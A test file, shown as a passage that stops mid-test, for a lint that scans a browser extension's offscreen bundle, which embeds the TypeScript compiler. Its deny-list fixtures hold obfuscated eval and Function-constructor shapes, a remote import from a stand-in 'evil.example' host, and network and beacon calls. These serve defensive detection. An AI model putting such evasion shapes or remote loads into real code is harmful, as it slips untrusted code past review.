import { createHash } from "node:crypto";
import fs from "node:fs";
import { createRequire } from "node:module";
import os from "node:os";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { afterEach, describe, expect, it } from "vitest";
import { listBuildEntries } from "../../scripts/buildEntries.ts";
import {
  analyzeOffscreenBundle,
  builtOffscreenLint,
  type CompilerIdentity,
  EXPECTED_EXEMPTIONS,
  lintOffscreenBundle,
  lockIntegrityOf,
  observeInstalledTypescript,
  TYPESCRIPT_PIN,
} from "../../scripts/offscreenAstLint.ts";
import {
  bindBundledCompiler,
  looksLikeCompiler,
  type SourceReport,
  sha256Of,
  typescriptPackagePath,
  typescriptSourceReportPlugin,
} from "../../scripts/typescriptSourceReport.ts";
import { buildEntryProblems, lintOffscreenDocument, uncoveredScriptFiles } from "./manifest-lint.ts";

// Fragments copied from the real minified production chunk of typescript 5.9.3 (chunks/offscreen-*.js, 3986456 B,
// sha256 10c63fba...cb3); only the surrounding code is shortened.
const NODE_SET = "db=new Set([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`]),fb=1;";
const NODE_BARE_PREFIX = "function mn2(e,t){return mn(e,`node:`)&&!mn(t,`node:`)?1:0}"; // bare `node:` is not a module name
// biome-ignore lint/suspicious/noTemplateCurlyInString: the fragment is compiler text that contains a literal `${`
const IMPORT_TEMPLATE = "function She(e,t){let n=SH(t);return`import(${n}${e}${n}).`}";
// biome-ignore lint/suspicious/noTemplateCurlyInString: the fragment is compiler text that contains a literal `${`
const IMPORT_TEMPLATE_2 = 'x=(a,i)=>`import("${i}").${a}`;';
const EVAL_1 = "function Yt(e){return Y(e)&&(e.escapedText===`eval`||e.escapedText===`arguments`)}";
const EVAL_2 = "function f(e){return(f2(e.right)||Y(e.right)&&e.right.escapedText===`eval`)}";
// The compiler's own uses of the name `Function` (minified shapes from the real chunk): 4 member-name constants, 3 enum reverse
// literals, 4 name arguments, 1 case label, 1 Function.prototype.toString.call.
const FN_ENUM = "e[e.Function=16]=`Function`,e[e.Function=1]=`Function`,e[e.Function=3]=`Function`;";
const FN_MEMBER = "e.Function=`__function`;";
const FN_ARGS =
  "wr=Gy(`Function`,0,!0);t.createIdentifier(`Function`);t.createIdentifier(`Function`);t.createIdentifier(`Function`);";
const FN_CASE = "switch(k){case`Function`:return 1}";
const FN_PROTO = "let s=Function.prototype.toString.call(e);";
const FUNCTION_DATA = [FN_ENUM, FN_MEMBER, FN_ARGS, FN_CASE, FN_PROTO].join("");
// The compiler's two `let{constructor,superCall}=r` sites (codefix "classSuperMustPrecedeThisAccess"), minified as in the real chunk.
const SC_HELPER = "function f_e(e,t,n,r){e.insertNodeAtConstructorStart(t,n,r),e.delete(t,r)}function OA(e){return e}";
const siteA = (use = "return[xq(oY,fQ.ChangeTracker.with(e,e=>f_e(e,t,i,a)),G.x)]"): string =>
  `function ga(e){let t=1,r=p_e(t,2);if(!r)return;let{constructor:i,superCall:a}=r;${use}}`;
const siteB = (use = "l2(n,OA(a.parent))&&f_e(e,t,a,o)"): string =>
  `function gb(e){let t=1,n=new Set;return Eq(e,d_e,(e,r)=>{let i=p_e(r.file,r.start);if(!i)return;let{constructor:a,superCall:o}=i;${use}})}`;
const SUPERCALL = [SC_HELPER, siteA(), siteB()].join("");
const MARKERS = `var a={createLanguageService:1,SyntaxKind:2};var v=\`${TYPESCRIPT_PIN.version}\`;`;
const PIN: CompilerIdentity = {
  version: TYPESCRIPT_PIN.version,
  librarySha256: TYPESCRIPT_PIN.librarySha256,
  lockIntegrity: TYPESCRIPT_PIN.lockIntegrity,
  consistentPath: true,
  bundledSha256: TYPESCRIPT_PIN.librarySha256,
};
const compiler = (extra = "", parts: readonly string[] = [NODE_SET, EVAL_1, EVAL_2]): string =>
  [MARKERS, ...parts, IMPORT_TEMPLATE, IMPORT_TEMPLATE_2, NODE_BARE_PREFIX, FUNCTION_DATA, SUPERCALL, extra].join("\n");
const lint = (src: string, id: CompilerIdentity | undefined = PIN): string[] => lintOffscreenBundle(src, id);
const fails = (src: string, id?: CompilerIdentity): void => {
  expect(lintOffscreenBundle(src, id).length).toBeGreaterThan(0);
};

describe("positive: the reviewed compiler fragments", () => {
  it("passes the real fragments in a marked chunk when the installed compiler matches the pin", () => {
    expect(lint(compiler())).toEqual([]);
  });

  it("reports the exemption counts as evidence", () => {
    expect(analyzeOffscreenBundle(compiler(), PIN).evidence).toEqual([
      'exempt inert shape "node-core-extras": 1 (expected 1)',
      'exempt inert shape "escapedText-eval": 2 (expected 2)',
      'exempt inert shape "function-enum-member-name": 4 (expected 4)',
      'exempt inert shape "function-enum-reverse-literal": 3 (expected 3)',
      'exempt inert shape "function-name-argument": 4 (expected 4)',
      'exempt inert shape "function-case-label": 1 (expected 1)',
      'exempt inert shape "function-prototype-toString": 1 (expected 1)',
      'exempt inert shape "superCall-destructure-direct": 1 (expected 1)',
      'exempt inert shape "superCall-destructure-parent": 1 (expected 1)',
    ]);
  });

  it("does not treat `import(` text inside a template literal as an import call (it is data, no exemption needed)", () => {
    expect(lintOffscreenBundle([IMPORT_TEMPLATE, IMPORT_TEMPLATE_2].join("\n"))).toEqual([]);
  });

  it("flags every use of the name `Function` outside the pinned compiler, whatever its shape", () => {
    expect(lintOffscreenBundle(FUNCTION_DATA).length).toBe(13);
  });

  it("does not treat the bare prefix `node:` as a module name", () => {
    expect(lintOffscreenBundle(NODE_BARE_PREFIX)).toEqual([]);
  });
});

describe("negative controls: prohibited operations still fail, with and without the compiler context", () => {
  const prohibited: [string, string][] = [
    ["eval call", "eval(x)"],
    ["indirect eval", "(0,eval)(x)"],
    ["self.eval", "self.eval(x)"],
    ["bracket eval", 'self["eval"]("1")'],
    ["concatenated eval", 'self["ev"+"al"]("1")'],
    ["new Function", "new Function('a')"],
    ["Function call", "Function('return 1')()"],
    ["global Function call", "globalThis.Function('return 1')()"],
    ["new member Function", "new globalThis.Function('a')"],
    ["bracket Function", 'globalThis["Function"]("a")'],
    ["Function alias", "var F=Function;F('a')"],
    ["node: require", 'require("node:fs")'],
    ["node: literal alone", 'x=["node:fs"]'],
    ["node: concatenation", 'x="node"+":fs"'],
    ["dynamic import non-literal", "import(x)"],
    ["dynamic import remote", 'import("https://evil.example/a.js")'],
    ["dynamic import protocol-relative", 'import("//evil.example/a.js")'],
    ["dynamic import bare", 'import("lodash")'],
    ["dynamic import node:", "import(`node:fs`)"],
    ["dynamic import with options", 'import("./a.js",{with:{}})'],
    ["static import remote", 'import x from "https://evil.example/a.js";'],
    ["static import bare", 'import x from "lodash";'],
    ["static re-export bare", 'export * from "lodash";'],
    ["fetch", "fetch(u)"],
    ["property fetch", "self.fetch(u)"],
    ["bracket fetch", 'self["fetch"](u)'],
    ["concatenated fetch", 'self["fe"+"tch"](u)'],
    ["XMLHttpRequest", "new XMLHttpRequest()"],
    ["WebSocket", "new WebSocket(u)"],
    ["EventSource", "new EventSource(u)"],
    ["sendBeacon", "navigator.sendBeacon(u)"],
    ["SharedWorker", "new SharedWorker(u)"],
    ["Worker", "new Worker(u)"],
    ["member Worker", "new self.Worker(u)"],
    ["importScripts", "importScripts(u)"],
    ["importScripts literal", "importScripts('a.js')"],
    ["WebAssembly", "WebAssembly.instantiate(b)"],
    ["tooling path", 'var p="tools/bench/run.ts";'],
  ];

  it.each(prohibited)("fails %s in a plain chunk", (_n, code) => {
    fails(code);
  });

  it.each(prohibited)("fails %s appended to a real-compiler chunk with the pin matching", (_n, code) => {
    fails(compiler(code), PIN);
  });

  it("fails closed on a chunk that does not parse", () => {
    expect(lintOffscreenBundle("function(")[0]).toContain("cannot be verified");
  });

  it("fails (does not crash or pass) on very deep left-nested expressions", () => {
    const deep = `x=${"a+".repeat(20000)}"eval";`;
    expect(lintOffscreenBundle(deep).length).toBeGreaterThan(0);
  }, 30_000);
});

describe("mutation: any change to an exempted fragment fails", () => {
  const text = (errors: string[]): string => errors.join("\n");

  it.each([
    ["call on the literal", "e.escapedText===`eval`(1)"],
    ["loose equality", "e.escapedText==`eval`"],
    ["inequality", "e.escapedText!==`eval`"],
    ["different property", "e.text===`eval`"],
    ["literal on the left", "`eval`===e.escapedText"],
    ["call in the access chain", "f().escapedText===`eval`"],
    ["computed property", "e[`escapedText`]===`eval`"],
    ["literal as a bracket key", "self[`eval`]"],
    ["literal as call argument", "g(`eval`)"],
    ["assignment instead of comparison", "e.escapedText=`eval`"],
  ])("rejects an eval literal with changed context: %s", (_n, code) => {
    expect(text(lint(compiler(`var z=${code};`)))).toMatch(/eval/);
    // Same count as the reviewed compiler (2): the mutated shape REPLACES the second comparison, so only its context can fail it.
    const replaced = compiler("", [NODE_SET, EVAL_1, `function f(e){return(${code})}`]);
    expect(text(lint(replaced))).toMatch(/"eval"|reference to eval/);
  });

  it("rejects a real eval call next to the exempt comparisons", () => {
    expect(text(lint(compiler("eval(1);")))).toContain("reference to eval");
  });

  it("rejects a third escapedText eval comparison (count 3, expected 2)", () => {
    expect(text(lint(compiler("var z=e.escapedText===`eval`;")))).toContain(
      'typescript exemption "escapedText-eval": found 3, expected 2',
    );
  });

  it("rejects a missing escapedText eval comparison (count 1, expected 2)", () => {
    const src = compiler("", [NODE_SET, EVAL_1]);
    expect(text(lint(src))).toContain('typescript exemption "escapedText-eval": found 1, expected 2');
  });

  it.each([
    ["one extra module", "db=new Set([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`,`node:fs`])"],
    ["one module fewer", "db=new Set([`node:sea`,`node:sqlite`,`node:test`])"],
    ["a module replaced", "db=new Set([`node:sea`,`node:sqlite`,`node:test`,`node:fs`])"],
    ["modules reordered", "db=new Set([`node:sqlite`,`node:sea`,`node:test`,`node:test/reporters`])"],
    ["a Map instead of a Set", "db=new Map([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`])"],
    ["a plain array", "db=[`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`]"],
    ["an extra constructor argument", "db=new Set([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`],x)"],
    ["a call on the array", "db=g([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`])"],
    ["an element that is not a literal", "db=new Set([`node:sea`,`node:sqlite`,`node:test`,x])"],
    ["a spread element", "db=new Set([`node:sea`,`node:sqlite`,`node:test`,...x])"],
  ])("rejects a changed node: list (%s)", (_n, list) => {
    expect(lint(compiler("", [`${list},fb=1;`, EVAL_1, EVAL_2])).length).toBeGreaterThan(0);
  });

  it("rejects the node: list twice (count 2, expected 1)", () => {
    const again = "dc=new Set([`node:sea`,`node:sqlite`,`node:test`,`node:test/reporters`]);";
    expect(text(lint(compiler("", [NODE_SET, again, EVAL_1, EVAL_2])))).toContain(
      'typescript exemption "node-core-extras": found 2, expected 1',
    );
  });

  it("rejects a node: module used as a call argument next to the real list", () => {
    expect(text(lint(compiler("g(`node:sea`);")))).toContain('node: module name "node:sea"');
  });

  it("rejects a missing node: list (count 0, expected 1)", () => {
    expect(text(lint(compiler("", [EVAL_1, EVAL_2])))).toContain(
      'typescript exemption "node-core-extras": found 0, expected 1',
    );
  });

  it("rejects a compiler chunk where nothing expected is present", () => {
    expect(text(lint(MARKERS))).toContain("found 0, expected");
  });

  it("keeps a tripwire on the expected counts", () => {
    expect(EXPECTED_EXEMPTIONS).toEqual({
      "node-core-extras": 1,
      "escapedText-eval": 2,
      "function-enum-member-name": 4,
      "function-enum-reverse-literal": 3,
      "function-name-argument": 4,
      "function-case-label": 1,
      "function-prototype-toString": 1,
      "superCall-destructure-direct": 1,
      "superCall-destructure-parent": 1,
    });
  });
});

describe("mutation: identity of the compiler", () => {
  it("applies no exemption without an observed identity", () => {
    fails(compiler());
  });

  it("rejects a different installed typescript version", () => {
    const out = lint(compiler(), { ...PIN, version: "5.9.4" }).join("\n");
    expect(out).toContain("does not match the pin");
    expect(out).toContain("eval");
  });

  it("rejects an installed typescript with different library bytes (sha256)", () => {
    expect(lint(compiler(), { ...PIN, librarySha256: "0".repeat(64) }).join("\n")).toContain("does not match the pin");
  });

  it("applies no exemption to the same fragments in a chunk that is not the compiler (a marker missing)", () => {
    for (const drop of ["createLanguageService", "SyntaxKind", TYPESCRIPT_PIN.version]) {
      expect(lint(compiler().replace(drop, "zzz")).length).toBeGreaterThan(0);
    }
  });

  it("applies no exemption when the chunk carries another compiler version string", () => {
    expect(lint(compiler().replace(`\`${TYPESCRIPT_PIN.version}\``, "`5.9.4`")).length).toBeGreaterThan(0);
  });

  it("applies no exemption to app code that merely contains the fragments", () => {
    expect(lint([NODE_SET, EVAL_1, EVAL_2].join("\n")).length).toBeGreaterThan(0);
  });
});

describe("integration with the offscreen document lint", () => {
  const html = '<html><head><script type="module" src="/chunks/o.js"></script></head><body></body></html>';

  it("uses the supplied bundle lint instead of the regex lint", () => {
    expect(
      lintOffscreenDocument(
        html,
        () => compiler(),
        (s) => lintOffscreenBundle(s, PIN),
      ),
    ).toEqual([]);
  });

  it("keeps the strict regex lint by default, where the compiler fragments fail", () => {
    expect(lintOffscreenDocument(html, () => compiler()).length).toBeGreaterThan(0);
  });

  it("prefixes AST findings with the script path", () => {
    const errors = lintOffscreenDocument(
      html,
      () => "fetch(u)",
      (s) => lintOffscreenBundle(s),
    );
    expect(errors[0]).toMatch(/^\/chunks\/o\.js: offscreen bundle: reference to fetch/);
  });
});

describe("the pin matches the installed package", () => {
  it("observes exactly the pinned version, library sha256, lockfile integrity and one real path", () => {
    const entry = new URL("../../entrypoints/offscreen/main.ts", import.meta.url).href;
    const lock = fileURLToPath(new URL("../../../../pnpm-lock.yaml", import.meta.url));
    const { bundledSha256: _bound, ...observedPin } = PIN;
    expect(observeInstalledTypescript(import.meta.url, [entry], lock)).toEqual(observedPin);
  });

  it("extracts the typescript@5.9.3 integrity from a lockfile and nothing for another version", () => {
    const lock =
      "packages:\n\n  typescript@5.9.3:\n    resolution: {integrity: sha512-abc==}\n    engines: {node: '>=14'}\n";
    expect(lockIntegrityOf(lock, "5.9.3")).toBe("sha512-abc==");
    expect(lockIntegrityOf(lock, "5.9.4")).toBeUndefined();
  });

  it("is the version declared in package.json", () => {
    const pkg = JSON.parse(fs.readFileSync(new URL("../../package.json", import.meta.url), "utf8")) as {
      dependencies: Record<string, string>;
    };
    expect(pkg.dependencies["typescript"]).toBe(TYPESCRIPT_PIN.version);
  });

  it("hashes the file that `typescript` resolves to", () => {
    const lib = createRequire(import.meta.url).resolve("typescript");
    expect(
      createHash("sha256")
        .update(new Uint8Array(fs.readFileSync(lib)))
        .digest("hex"),
    ).toBe(TYPESCRIPT_PIN.librarySha256);
  });
});

describe("B1: the offscreen chunk is self-contained and every script file is covered", () => {
  const importing: [string, string][] = [
    ["static import of a relative file", 'import "./shared.js";'],
    ["static import of a relative file with bindings", 'import{a}from"./shared.js";a();'],
    ["static import escaping the directory", 'import{a}from"../content-scripts/content.js";'],
    ["static import of ../content.js", 'import"../content.js";'],
    ["static import of a file that does not exist", 'import"./missing.js";'],
    ["export-from a relative file", 'export*from"./shared.js";'],
    ["export-from escaping the directory", 'export{a}from"../background.js";'],
    ["dynamic import of a relative file", 'import("./shared.js")'],
    ["dynamic import escaping the directory", 'import("../content-scripts/content.js")'],
    ["dynamic import of a missing file", 'import("./missing.js")'],
    ["dynamic import of an absolute path", 'import("/chunks/shared.js")'],
    ["import = require", 'import x = require("./a.js");'],
  ];
  it.each(importing)("fails %s in a plain chunk", (_n, code) => {
    fails(code);
  });
  it.each(importing)("fails %s next to the real-compiler fragments", (_n, code) => {
    fails(compiler(code), PIN);
  });
  it("fails the offscreen document lint when the script it loads imports another file (the file is never read)", () => {
    const html = '<html><head><script type="module" src="/chunks/o.js"></script></head><body></body></html>';
    const reads: string[] = [];
    const errors = lintOffscreenDocument(
      html,
      (rel) => {
        reads.push(rel);
        return 'import"./shared.js";var a=1;';
      },
      (s) => lintOffscreenBundle(s, PIN),
    );
    expect(errors.join("\n")).toContain("must be self-contained");
    expect(reads).toEqual(["chunks/o.js"]);
  });

  const manifest = {
    background: { service_worker: "background.js" },
    content_scripts: [{ matches: ["https://github.com/*"], js: ["content-scripts/content.js"] }],
  };
  const known = [
    "manifest.json",
    "offscreen.html",
    "background.js",
    "content-scripts/content.js",
    "lazy.js",
    "chunks/o.js",
  ];
  it("accepts a build whose scripts are all declared", () => {
    expect(uncoveredScriptFiles(manifest, ["/chunks/o.js"], known)).toEqual([]);
  });
  it.each([
    ["a shared chunk", "chunks/shared-abc.js"],
    ["a module file", "chunks/x.mjs"],
    ["a stray script", "extra.js"],
    ["an uppercase extension", "chunks/X.JS"],
    ["a second offscreen script", "chunks/o2.js"],
  ])("fails %s that no lint covers", (_n, file) => {
    expect(uncoveredScriptFiles(manifest, ["/chunks/o.js"], [...known, file]).join("\n")).toContain(file);
  });
  it("does not count the offscreen script when the document does not load it", () => {
    expect(uncoveredScriptFiles(manifest, [], known).join("\n")).toContain("chunks/o.js");
  });
  it("ignores non-script files", () => {
    expect(uncoveredScriptFiles(manifest, ["/chunks/o.js"], [...known, "icon.png", "style.css"])).toEqual([]);
  });
});

describe("B2: executable Function and Worker primitives", () => {
  const primitives: [string, string][] = [
    ["Function.prototype.constructor", 'Function.prototype.constructor("return 1")()'],
    ["(0,self.Function)", '(0,self.Function)("x")()'],
    ["alias of globalThis.Function", 'const F=globalThis.Function;F("x")'],
    ["Reflect.construct(self.Function)", 'Reflect.construct(self.Function,["x"])'],
    ["Reflect.get(self,'Function')", 'Reflect.get(self,"Function")("x")'],
    ["Reflect.get(self,`Function`)", "Reflect.get(self,`Function`)(`x`)"],
    ["new (Reflect.get(self,'Worker'))()", 'new (Reflect.get(self,"Worker"))()'],
    ["alias of self.Worker", "const W=self.Worker;new W()"],
    ["arrow .constructor", '(()=>{}).constructor("x")()'],
    ["async function prototype .constructor", 'Object.getPrototypeOf(async function(){}).constructor("x")'],
    ["new .constructor", 'new (function(){}).constructor("x")'],
    ["bracket constructor", 'x["constructor"]("y")'],
    ["concatenated constructor", 'x["con"+"structor"]("y")'],
    ["bare Function string as an argument", 'g("Function")'],
    ["bare eval string as an argument", 'g("eval")'],
    ["bare fetch string as an argument", 'g("fetch")'],
    // biome-ignore lint/suspicious/noTemplateCurlyInString: the fixture is source text containing a template substitution
    ["template-folded eval", "self[`ev${`al`}`]"],
    ["fromCharCode-built eval", "self[String.fromCharCode(101,118,97,108)]"],
    ["join-built fetch", 'self[["fe","tch"].join("")]'],
    ["join-built Function", 'self[["Func","tion"].join("")]'],
    ["string setTimeout", 'setTimeout("x")'],
    ["string setInterval template", "setInterval(`x`,1)"],
    ["member string setTimeout", 'self.setTimeout("x",1)'],
    ["document.write", 'document.write("<script>")'],
    ["document.createElement script", 'document.createElement("script")'],
    ["document.createElement non-constant", "document.createElement(t)"],
    ["document.createElement iframe", 'document.createElement("IFRAME")'],
    ["window.open", "window.open(u)"],
    ["bare open", "open(u)"],
    ["location assignment", 'location="https://x.example/"'],
    ["location.href assignment", 'location.href="https://x.example/"'],
    ["window.location assignment", 'window.location="https://x.example/"'],
    ["Image beacon", "new Image().src=u"],
    ["WebTransport", "new WebTransport(u)"],
    ["RTCPeerConnection", "new RTCPeerConnection()"],
    ["BroadcastChannel", 'new BroadcastChannel("c")'],
    ["navigator.serviceWorker", "navigator.serviceWorker.register(u)"],
    ["tagged .constructor", "x.constructor`return 1`"],
    ["tagged generator .constructor", "(function*(){}).constructor`x`"],
    ["tagged bracket constructor", 'x["constructor"]`x`'],
    ["tagged eval", "eval`1`"],
    ["tagged Function", "Function`return 1`"],
    ["tagged member Function", "self.Function`return 1`"],
    ["tagged bracket eval", 'self["eval"]`1`'],
    ["tagged folded eval", 'self["ev"+"al"]`1`'],
    ["tagged setTimeout", "setTimeout`x`"],
    ["tagged member setInterval", "self.setInterval`x`"],
    ["aliased .constructor", 'var C=x.constructor;C("x")'],
    [".constructor.call", 'x.constructor.call(null,"x")'],
    ["Reflect.apply of .constructor", 'Reflect.apply(x.constructor,null,["x"])'],
    ["constructor read passed along", "g(x.constructor)"],
    ["destructured constructor", 'const {constructor:C}=x;C("x")'],
    ["shorthand destructured constructor", 'const {constructor}=x;constructor("x")'],
    ["nested destructured constructor", "const {a:{constructor:C}}=x;"],
    ["assignment-destructured constructor", "({constructor:C}=x);"],
    ["string-key destructured constructor", 'const {"constructor":C}=x;'],
  ];
  it.each(primitives)("fails %s in a plain chunk", (_n, code) => {
    fails(code);
  });
  it.each(primitives)("fails %s next to the real-compiler fragments with the pin matching", (_n, code) => {
    fails(compiler(code), PIN);
  });

  it("does not flag the harmless look-alikes the compiler itself uses", () => {
    const benign =
      "setTimeout(f,0);x.open(1);t.join(``);String.fromCharCode(...a);e.write(s);var o={constructor:1,location:i};";
    expect(lintOffscreenBundle(benign)).toEqual([]);
  });

  // Replace one exempt shape by a mutated one so the counts of the other shapes stay the same: only its context can fail it.
  const replace = (from: string, to: string): string => compiler().replace(from, to);
  const mutants: [string, string, string][] = [
    ["enum member name assigned a call", FN_MEMBER, "e.Function=g();"],
    ["enum member name assigned an identifier", FN_MEMBER, "e.Function=x;"],
    ["enum member name read, not assigned", FN_MEMBER, "g(e.Function);"],
    ["enum member name called", FN_MEMBER, "e.Function(1);"],
    ["enum member name on a call chain", FN_MEMBER, "f().Function=`__function`;"],
    [
      "reverse literal not under an assignment index",
      FN_ENUM,
      "e[k]=`Function`,e[e.Function=1]=`Function`,e[e.Function=3]=`Function`;",
    ],
    [
      "reverse literal used as a key",
      FN_ENUM,
      "e[e.Function=16]=`Function`,e[e.Function=1]=`Function`,e[`Function`]=3;",
    ],
    ["name argument with a non-constant argument", FN_ARGS, FN_ARGS.replace("0,!0", "x,!0")],
    ["name argument as the second argument", FN_ARGS, FN_ARGS.replace("Gy(`Function`,0,!0)", "Gy(0,`Function`,!0)")],
    ["name argument to Reflect.get", FN_ARGS, FN_ARGS.replace("Gy(`Function`,0,!0)", "Reflect.get(self,`Function`)")],
    ["name argument to another member", FN_ARGS, FN_ARGS.replace("Gy(`Function`,0,!0)", "a.b(`Function`)")],
    [
      "name argument to a member create call",
      FN_ARGS,
      FN_ARGS.replace("t.createIdentifier(`Function`);", "t.createThing(`Function`);"),
    ],
    ["case label turned into an index", FN_CASE, "y[`Function`];"],
    ["case label turned into a default", FN_CASE, "switch(k){default:z=`Function`}"],
    ["prototype constructor", FN_PROTO, "let s=Function.prototype.constructor(e);"],
    ["prototype without .call", FN_PROTO, "let s=Function.prototype.toString;"],
    ["prototype other member", FN_PROTO, "let s=Function.prototype.call.call(e);"],
    ["prototype toString.apply", FN_PROTO, "let s=Function.prototype.toString.apply(e);"],
    ["Function.bind", FN_PROTO, "let s=Function.bind(e);"],
    ["Function.prototype.toString.call not called", FN_PROTO, "let s=Function.prototype.toString.call;"],
  ];
  it.each(mutants)("rejects a replaced shape: %s", (_n, from, to) => {
    const out = lint(replace(from, to)).join("\n");
    expect(out).toMatch(/Function|found \d+, expected/);
    expect(lint(replace(from, to)).length).toBeGreaterThan(0);
  });
  it.each(mutants)("also rejects it without the pin: %s", (_n, from, to) => {
    expect(lint(replace(from, to), undefined).length).toBeGreaterThan(0);
  });

  it("rejects an extra instance of each Function shape (count + 1)", () => {
    for (const extra of [
      "e.Function=2;",
      "e[e.Function=4]=`Function`;",
      "Gz(`Function`,1,!1);",
      "t.createIdentifier(`Function`);",
      "switch(k){case`Function`:return 2}",
      "Function.prototype.toString.call(e);",
    ])
      expect(lint(compiler(extra)).join("\n")).toMatch(/found \d+, expected \d+/);
  });

  it.each([
    ["lockfile integrity differs", { ...PIN, lockIntegrity: "sha512-other" }],
    ["lockfile integrity unknown", { version: PIN.version, librarySha256: PIN.librarySha256, consistentPath: true }],
    ["typescript resolves to different real paths", { ...PIN, consistentPath: false }],
    ["typescript path consistency unknown", { ...PIN, consistentPath: undefined }],
  ])("applies no exemption when %s", (_n, id) => {
    const out = lint(compiler(), id as CompilerIdentity).join("\n");
    expect(out).toContain("does not match the pin");
    expect(out).toContain("Function");
  });
});

describe("the check-built wiring", () => {
  it("builtOffscreenLint logs the chunk size, sha256 and exemption counts, and returns the errors", () => {
    const lines: string[] = [];
    const src = compiler();
    const run = builtOffscreenLint(PIN, (l) => lines.push(l));
    expect(run(src)).toEqual([]);
    expect(lines[0]).toBe(
      `offscreen lint: chunk ${Buffer.byteLength(src)} B, sha256 ${createHash("sha256").update(src).digest("hex")}`,
    );
    expect(lines.slice(1).every((l) => l.startsWith("offscreen lint: exempt inert shape"))).toBe(true);
    expect(lines).toHaveLength(10);
    expect(builtOffscreenLint(PIN, () => {})(compiler("eval(1);")).length).toBeGreaterThan(0);
    expect(builtOffscreenLint({ ...PIN, librarySha256: "0" }, () => {})(src).length).toBeGreaterThan(0);
  });

  it("check-built.ts uses that closure, the multi-resolution identity and the coverage gate", () => {
    const text = fs.readFileSync(new URL("../../scripts/check-built.ts", import.meta.url), "utf8");
    expect(text).toContain("builtOffscreenLint(installedTypescript");
    expect(text).toContain("entrypoints/offscreen/main.ts");
    expect(text).toContain("pnpm-lock.yaml");
    expect(text).toContain("uncoveredScriptFiles(");
  });
});

describe("N1/N2: tagged templates and every .constructor read", () => {
  it("does not flag the compiler's inert uses of the word (object keys, string comparisons, case labels, name arguments)", () => {
    const benign =
      "var o={constructor:137,case:84};x=t.name.escapedText!==`constructor`;switch(k){case`class`:case`constructor`:return`constructor`}t.createPropertyAccessExpression(c8(t.createThis(),8),`constructor`);";
    expect(lintOffscreenBundle(benign)).toEqual([]);
  });

  const withSites = (a: string, b: string): string => compiler().replace(siteA(), a).replace(siteB(), b);
  const shapeMutants: [string, string][] = [
    ["a different second key", "let{constructor:i,other:a}=r;"],
    ["reversed keys", "let{superCall:a,constructor:i}=r;"],
    ["only constructor", "let{constructor:i}=r;"],
    ["an extra key", "let{constructor:i,superCall:a,z:q}=r;"],
    ["a call initializer", "let{constructor:i,superCall:a}=f();"],
    ["a member initializer", "let{constructor:i,superCall:a}=s.t;"],
    ["a rest element", "let{constructor:i,...a}=r;"],
    ["a default value", "let{constructor:i=g,superCall:a}=r;"],
    ["shorthand constructor", "let{constructor,superCall:a}=r;"],
    ["an assignment pattern", "({constructor:i,superCall:a}=r);"],
  ];
  it.each(shapeMutants)("rejects a replaced superCall destructure shape: %s", (_n, to) => {
    const src = compiler().replace("let{constructor:i,superCall:a}=r;", to);
    expect(lint(src).length).toBeGreaterThan(0);
    expect(lint(src, undefined).length).toBeGreaterThan(0);
  });

  it("accepts exactly the two reviewed sites, in a plain compiler chunk and in a fixture of each alone", () => {
    expect(lint(compiler())).toEqual([]);
    expect(analyzeOffscreenBundle(compiler(), PIN).errors).toEqual([]);
  });

  // Hostile USES of the bound names (a valid use of both names is kept so only the extra use can fail the site).
  const hostileUses: [string, string][] = [
    ["called", 'i("return 1")()'],
    ["optional call", 'i?.("return 1")'],
    ["tagged", "i`return 1`"],
    ["new target", 'new i("return 1")'],
    ["call receiver", 'i.call(null,"x")'],
    ["apply receiver", 'i.apply(null,["x"])'],
    ["bind receiver", 'i.bind(null)("x")'],
    ["var alias", "var f=i;f('x')"],
    ["let alias", "let f=i;f('x')"],
    ["return value", "return i"],
    ["array element", "var z=[i]"],
    ["object value", "var z={k:i}"],
    ["shorthand object", "var z={i}"],
    ["assignment source", "x=i"],
    ["logical operand", "var z=i||g"],
    ["conditional operand", "var z=g?i:h"],
    ["typeof", "var z=typeof i"],
    ["property read other than parent", "g(i.name)"],
    ["spread argument", "g(...[i])"],
    ["Reflect.apply argument", 'Reflect.apply(i,null,["x"])'],
    ["Object.assign argument", "Object.assign(o,i)"],
    ["argument of a member call", "o.run(i)"],
    ["argument of an unknown function", "unknownFn(e,t,i,a)"],
    ["super call value called", "a(1)"],
    ["super call value tagged", "a`x`"],
    ["closure that calls it", "(()=>i('x'))()"],
    ["closure that calls it later", "setTimeout(()=>i('x'),1)"],
    ["shadowed redeclaration", "{let i=1;f_e(e,t,i,a)}"],
    ["nested function parameter shadow", "var g=function(i){return f_e(e,t,i,a)}"],
    ["var redeclaration", "var i=2"],
    ["catch variable shadow", "try{}catch(i){f_e(e,t,i,a)}"],
  ];
  it.each(hostileUses)("rejects the site when the bound name is used: %s", (_n, use) => {
    const src = withSites(siteA(`f_e(e,t,i,a);${use}`), siteB());
    const out = lint(src).join("\n");
    expect(out).toContain("destructured constructor member");
    expect(lint(withSites(siteA(`f_e(e,t,i,a);${use}`), siteB()), undefined).join("\n")).toContain(
      "destructured constructor member",
    );
  });
  const oneUseReplacements = hostileUses.filter(([, u]) => (u.match(/\bi\b/g) ?? []).length === 1 && !u.includes("a"));
  it.each(oneUseReplacements)("rejects the site when its only use of the name is replaced by: %s", (_n, use) => {
    const src = withSites(siteA(`${use};f_e(e,t,0,a)`), siteB());
    expect(lint(src).join("\n")).toContain("destructured constructor member");
  });
  it.each(hostileUses)("rejects site B when the bound name is used: %s", (_n, use) => {
    const useB = use.replace(/\bi\b/g, "a").replace("a(1)", "o(1)");
    const src = withSites(siteA(), siteB(`l2(n,OA(a.parent))&&f_e(e,t,a,o);${useB}`));
    expect(lint(src).join("\n")).toContain("destructured constructor member");
  });

  it("rejects the reviewer's hostile probe", () => {
    const probe = "function p(){const r=function(){};let{constructor:i,superCall:a}=r;i('return 1')()}";
    expect(lint(compiler(probe)).join("\n")).toContain("destructured constructor member");
  });
  it.each([
    ["no use at all", "return 1"],
    ["only one name used", "f_e(e,t,i,i)"],
    ["a use after the closure with an extra argument position of a different function", "f_e(e,t,i,a);OA(i)"],
  ])("rejects a site with an unreviewed use signature: %s", (_n, use) => {
    expect(lint(withSites(siteA(use), siteB())).join("\n")).toContain("destructured constructor member");
  });
  it("rejects a site whose callee passes the value on unsafely (the helper calls its parameter)", () => {
